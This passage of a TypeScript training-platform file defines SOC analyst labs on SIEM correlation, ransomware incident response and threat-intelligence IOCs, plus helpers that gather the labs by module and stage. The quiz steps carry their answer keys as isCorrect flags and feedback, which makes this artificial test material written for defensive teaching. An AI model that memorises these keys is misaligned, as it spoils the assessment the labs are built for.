      learningOutcome: 'Use SIEM filters effectively'
    },
    {
      id: 3,
      phase: 'hands_on',
      title: 'Investigate with Correlation',
      instruction: 'You see an alert: "Suspicious PowerShell on WORKSTATION-012"\n\nThe SIEM shows correlated events:\n• Same host: 5 failed logins (2 min ago)\n• Same host: New scheduled task created (1 min ago)\n• Same user: Login from new location (5 min ago)\n\nWhat does correlation tell you?',
      validation: {
        type: 'select',
        options: [
          { id: 'attack', label: 'Attack chain: Compromised account → Persistence → Execution', isCorrect: true },
          { id: 'false', label: 'Likely false positive - too many alerts', isCorrect: false },
          { id: 'unrelated', label: 'These events are unrelated', isCorrect: false },
          { id: 'normal', label: 'Normal user behavior', isCorrect: false }
        ],
        feedback: {
          correct: 'Excellent! Correlation reveals the attack story: breach → persist → execute.',
          incorrect: 'Related events on the same host/user often indicate connected malicious activity.'
        }
      },
      learningOutcome: 'Use SIEM correlation to understand attack context',
      consequence: {
        correct: { message: 'Attack chain identified via correlation', terminalOutput: ['[SIEM] Correlation: Attack chain confirmed'] },
        incorrect: { message: 'Missed correlation - investigation incomplete', riskScoreChange: 5 }
      }
    },
    {
      id: 4,
      phase: 'takeaway',
      title: 'SIEM Mastery',
      instruction: 'You\'ve learned essential SIEM operations!\n\nKey skills:\n✓ Alert prioritization by severity\n✓ Effective queue filtering\n✓ Correlation for context\n✓ Attack chain identification\n\nThe SIEM is your command center - master it.',
      learningOutcome: 'Operate a SIEM dashboard effectively',
      terminalOutput: [
        '[LAB] SIEM Operations Complete',
        '[LAB] Achievement: Dashboard Commander 📊'
      ]
    }
  ]
};

// Incident Response Lab - Module 14
export const incidentResponseLab: LabDefinition = {
  id: 'lab-ir-001',
  title: 'Incident Response Workflow',
  description: 'Practice the full incident response lifecycle from detection to lessons learned.',
  moduleId: 14,
  difficulty: 'intermediate',
  duration: 45,
  objectives: [
    'Follow the IR lifecycle (Detect → Contain → Eradicate → Recover)',
    'Make containment decisions',
    'Document incident properly',
    'Conduct post-incident review'
  ],
  prerequisites: ['Module 11: Alert Triage', 'Module 12: Escalation'],
  passingScore: 75,
  tags: ['incident-response', 'containment', 'ir-lifecycle'],
  steps: [
    {
      id: 0,
      phase: 'concept',
      title: 'The IR Lifecycle',
      instruction: 'Incident Response follows a structured lifecycle:\n\n1. PREPARATION - Before incidents happen\n2. DETECTION & ANALYSIS - Finding and understanding incidents\n3. CONTAINMENT - Stopping the spread\n4. ERADICATION - Removing the threat\n5. RECOVERY - Restoring normal operations\n6. LESSONS LEARNED - Improving for next time',
      learningOutcome: 'Understand the incident response lifecycle phases',
      terminalOutput: [
        '[IR] NIST SP 800-61 Incident Response Framework',
        '[IR] Your role: L1 analyst in Detection & Containment',
        '[IR] Remember: Contain FIRST, investigate after'
      ]
    },
    {
      id: 1,
      phase: 'hands_on',
      title: 'Incident Declared',
      instruction: 'INCIDENT ALERT: Ransomware detected on SERVER-DB01 (database server)\n\nThe malware is actively encrypting files. You have seconds to act.\n\nWhat is your FIRST action?',
      validation: {
        type: 'select',
        options: [
          { id: 'isolate', label: 'Isolate the server from the network immediately', isCorrect: true },
          { id: 'investigate', label: 'Investigate how the ransomware got in', isCorrect: false },
          { id: 'backup', label: 'Check if backups exist', isCorrect: false },
          { id: 'call', label: 'Call the server owner to inform them', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! CONTAIN FIRST. Stop the spread before investigating. Every second matters.',
          incorrect: 'With active ransomware, containment is critical. Stop the spread first!'
        }
      },
      learningOutcome: 'Prioritize containment during active incidents',
      consequence: {
        correct: { message: 'Server isolated - encryption stopped!', terminalOutput: ['[IR] SERVER-DB01 isolated from network', '[IR] Encryption halted at 23% of files'] },
        incorrect: { message: 'Delay allowed encryption to continue', alertsChange: 3, riskScoreChange: 20 }
      },
      timeLimit: 30
    },
    {
      id: 2,
      phase: 'hands_on',
      title: 'Scope Assessment',
      instruction: 'Server is isolated. Now assess the scope.\n\nNetwork scan shows:\n• SERVER-DB01: Infected (isolated)\n• SERVER-APP01: Suspicious outbound traffic\n• WORKSTATION-022: Ransomware note on desktop\n• WORKSTATION-023: Normal activity\n\nHow many systems need containment?',
      validation: {
        type: 'select',
        options: [
          { id: 'three', label: '3 systems: DB01, APP01, and WORKSTATION-022', isCorrect: true },
          { id: 'one', label: '1 system: Only DB01', isCorrect: false },
          { id: 'two', label: '2 systems: DB01 and WS-022', isCorrect: false },
          { id: 'all', label: 'All systems including WS-023', isCorrect: false }
        ],
        feedback: {
          correct: 'Correct! Three systems show signs of compromise. Suspicious traffic from APP01 is a red flag.',
          incorrect: 'Look for any signs of compromise. Suspicious traffic = potential lateral movement.'
        }
      },
      learningOutcome: 'Accurately scope incident impact'
    },
    {
      id: 3,
      phase: 'hands_on',
      title: 'Evidence Preservation',
      instruction: 'Before eradication, what evidence must be preserved?',
      validation: {
        type: 'multi_select',
        options: [
          { id: 'memory', label: 'Memory dumps of infected systems', isCorrect: true },
          { id: 'logs', label: 'All relevant logs before they rotate', isCorrect: true },
          { id: 'malware', label: 'Ransomware samples', isCorrect: true },
          { id: 'ransom', label: 'Ransom note content', isCorrect: true },
          { id: 'lunch', label: 'CCTV footage of the IT area', isCorrect: false }
        ],
        feedback: {
          correct: 'Comprehensive evidence collection. This supports root cause analysis and potential legal action.',
          incorrect: 'Focus on digital evidence directly related to the attack.'
        }
      },
      learningOutcome: 'Preserve evidence during incident response'
    },
    {
      id: 4,
      phase: 'interpret',
      title: 'Document the Incident',
      instruction: 'Complete the incident documentation with critical fields.',
      validation: {
        type: 'multi_select',
        options: [
          { id: 'timeline', label: 'Complete timeline of events', isCorrect: true },
          { id: 'iocs', label: 'Indicators of Compromise', isCorrect: true },
          { id: 'actions', label: 'Actions taken and by whom', isCorrect: true },
          { id: 'impact', label: 'Business impact assessment', isCorrect: true },
          { id: 'blame', label: 'Who is at fault', isCorrect: false }
        ],
        feedback: {
          correct: 'Professional documentation. This supports lessons learned and future prevention.',
          incorrect: 'Documentation should be factual and action-focused, not blame-focused.'
        }
      },
      learningOutcome: 'Document incidents professionally'
    },
    {
      id: 5,
      phase: 'takeaway',
      title: 'Incident Contained',
      instruction: 'Excellent work! You successfully contained a ransomware incident.\n\nIR Skills Applied:\n✓ Immediate containment\n✓ Scope assessment\n✓ Evidence preservation\n✓ Professional documentation\n\nNext steps: Eradication, recovery, and lessons learned.',
      learningOutcome: 'Execute incident response containment effectively',
      terminalOutput: [
        '[IR] Incident Contained: RANSOMWARE-2024-001',
        '[IR] Impact limited: 3 systems, 23% encryption',
        '[IR] Evidence preserved for analysis',
        '[IR] Achievement: First Responder 🚨'
      ]
    }
  ]
};

// Threat Intelligence Lab - Module 5
export const threatIntelLab: LabDefinition = {
  id: 'lab-threat-intel-001',
  title: 'Threat Intelligence Basics',
  description: 'Learn to consume and apply threat intelligence to enhance detection and response.',
  moduleId: 5,
  difficulty: 'beginner',
  duration: 25,
  objectives: [
    'Understand threat intelligence types',
    'Use IOCs for detection',
    'Apply TI to investigations',
    'Contribute to TI sharing'
  ],
  prerequisites: ['Module 3: Operating Systems', 'Module 4: Network Fundamentals'],
  passingScore: 70,
  tags: ['threat-intelligence', 'iocs', 'detection'],
  steps: [
    {
      id: 0,
      phase: 'concept',
      title: 'What is Threat Intelligence?',
      instruction: 'Threat Intelligence (TI) is knowledge about threats that helps you detect, prevent, and respond to attacks. It transforms raw data into actionable insights.',
      learningOutcome: 'Define threat intelligence and its purpose',
      terminalOutput: [
        '[TI] Threat Intel = Data + Context + Analysis',
        '[TI] Types: Strategic, Tactical, Operational',
        '[TI] SOC uses: IOCs, TTPs, Attribution'
      ]
    },
    {
      id: 1,
      phase: 'hands_on',
      title: 'IOC Types',
      instruction: 'Which of these are valid Indicators of Compromise (IOCs)?',
      validation: {
        type: 'multi_select',
        options: [
          { id: 'ip', label: 'Malicious IP address: 185.220.101.45', isCorrect: true },
          { id: 'hash', label: 'File hash: a1b2c3d4e5f6...', isCorrect: true },
          { id: 'domain', label: 'Malware domain: evil-server.ru', isCorrect: true },
          { id: 'email', label: 'Phishing sender: attacker@fake.com', isCorrect: true },
          { id: 'opinion', label: 'Opinion: Russia is attacking us', isCorrect: false }
        ],
        feedback: {
          correct: 'All technical indicators are valid IOCs. Opinions are not.',
          incorrect: 'IOCs are technical, observable artifacts - not opinions.'
        }
      },
      learningOutcome: 'Identify valid Indicators of Compromise'
    },
    {
      id: 2,
      phase: 'hands_on',
      title: 'Apply TI to Detection',
      instruction: 'You receive this TI alert:\n\n"APT group actively targeting finance sector using:\n• Domain: update-service[.]com\n• IP: 45.77.65.211\n• Technique: Spear phishing with Excel macros"\n\nYour company is in finance. What action?',
      validation: {
        type: 'select',
        options: [
          { id: 'block', label: 'Add IOCs to blocklists and create detection rules', isCorrect: true },
          { id: 'ignore', label: 'Ignore - we have antivirus', isCorrect: false },
          { id: 'wait', label: 'Wait until we see an attack', isCorrect: false },
          { id: 'panic', label: 'Shut down all email access', isCorrect: false }
        ],
        feedback: {
          correct: 'Proactive blocking! Add to firewall/proxy/email gateway and create SIEM rules.',
          incorrect: 'Threat intelligence is for proactive defense, not reactive waiting.'
        }
      },
      learningOutcome: 'Apply threat intelligence proactively'
    },
    {
      id: 3,
      phase: 'takeaway',
      title: 'TI Enabled',
      instruction: 'You now understand threat intelligence basics!\n\nKey concepts:\n✓ IOC types (IPs, hashes, domains, emails)\n✓ Proactive application\n✓ Context matters\n✓ Share to protect others',
      learningOutcome: 'Consume and apply threat intelligence',
      terminalOutput: [
        '[LAB] Threat Intelligence Complete',
        '[LAB] Achievement: Intel Analyst 🎯'
      ]
    }
  ]
};

// Import all module labs
import {
  module1Labs, module2Labs, module3Labs, module4Labs, module5Labs,
  module6Labs, module7Labs, module8Labs, module9Labs, module10Labs,
  module11Labs, module12Labs, module13Labs, module14Labs, module15Labs,
  module16Labs, module17Labs, module18Labs, module19Labs,
  getLabsForModule as getModuleLabs,
} from "./allModuleLabs";

// Expanded gold-standard labs
import { module7ExpandedLabs, module8ExpandedLabs, module9ExpandedLabs } from "./socAdvancedLabs";
import { module10ExpandedLabs, module11ExpandedLabs, module12ExpandedLabs, module13ExpandedLabs, module14ExpandedLabs, module15ExpandedLabs, module16ExpandedLabs, module17ExpandedLabs, module18ExpandedLabs, module19ExpandedLabs } from "./socAdvancedLabsExtended";

// CCNA labs
import { allCCNALabs } from "./ccnaLabDefinitions";

// Export all labs combined from original definitions and module labs
export const allLabs: LabDefinition[] = [
  // Original comprehensive labs
  alertTriageLab,
  phishingInvestigationLab,
  certInReportingLab,
  logAnalysisLab,
  siemOperationsLab,
  incidentResponseLab,
  threatIntelLab,
  // CCNA labs
  ...allCCNALabs,
  // Module-specific labs - ALL 19 modules (expanded first, then originals)
  ...module7ExpandedLabs,
  ...module8ExpandedLabs,
  ...module9ExpandedLabs,
  ...module10ExpandedLabs,
  ...module11ExpandedLabs,
  ...module12ExpandedLabs,
  ...module13ExpandedLabs,
  ...module14ExpandedLabs,
  ...module15ExpandedLabs,
  ...module16ExpandedLabs,
  ...module17ExpandedLabs,
  ...module18ExpandedLabs,
  ...module19ExpandedLabs,
  ...module1Labs,
  ...module2Labs,
  ...module3Labs,
  ...module4Labs,
  ...module5Labs,
  ...module6Labs,
  ...module7Labs,
  ...module8Labs,
  ...module9Labs,
  ...module10Labs,
  ...module11Labs,
  ...module12Labs,
  ...module13Labs,
  ...module14Labs,
  ...module15Labs,
  ...module16Labs,
  ...module17Labs,
  ...module18Labs,
  ...module19Labs,
  // Free access labs (available to all registered users)
  ...freeLabs,
];

export const getLabById = (labId: string): LabDefinition | undefined => {
  return allLabs.find(lab => lab.id === labId);
};

export const getLabsByModule = (moduleId: number): LabDefinition[] => {
  // First check original labs
  const originalLabs = allLabs.filter(lab => lab.moduleId === moduleId);
  // Then get module-specific labs
  const moduleLabs = getModuleLabs(moduleId);
  // Combine and dedupe by ID
  const combined = [...originalLabs];
  moduleLabs.forEach(lab => {
    if (!combined.find(l => l.id === lab.id)) {
      combined.push(lab);
    }
  });
  return combined;
};

export const getLabsByDifficulty = (difficulty: LabDefinition['difficulty']): LabDefinition[] => {
  return allLabs.filter(lab => lab.difficulty === difficulty);
};

// Get total labs count per module
export const getLabCountByModule = (): Record<number, number> => {
  const counts: Record<number, number> = {};
  allLabs.forEach(lab => {
    counts[lab.moduleId] = (counts[lab.moduleId] || 0) + 1;
  });
  return counts;
};

// Get all labs for a stage
export const getLabsByStage = (stage: 'foundation' | 'controlled' | 'operational' | 'readiness'): LabDefinition[] => {
  const stageModules: Record<string, number[]> = {
    foundation: [1, 2, 3, 4, 5, 6],
    controlled: [7, 8, 9, 10, 11, 12],
    operational: [13, 14, 15, 16, 17],
    readiness: [18, 19]
  };
  return allLabs.filter(lab => stageModules[stage].includes(lab.moduleId));
};
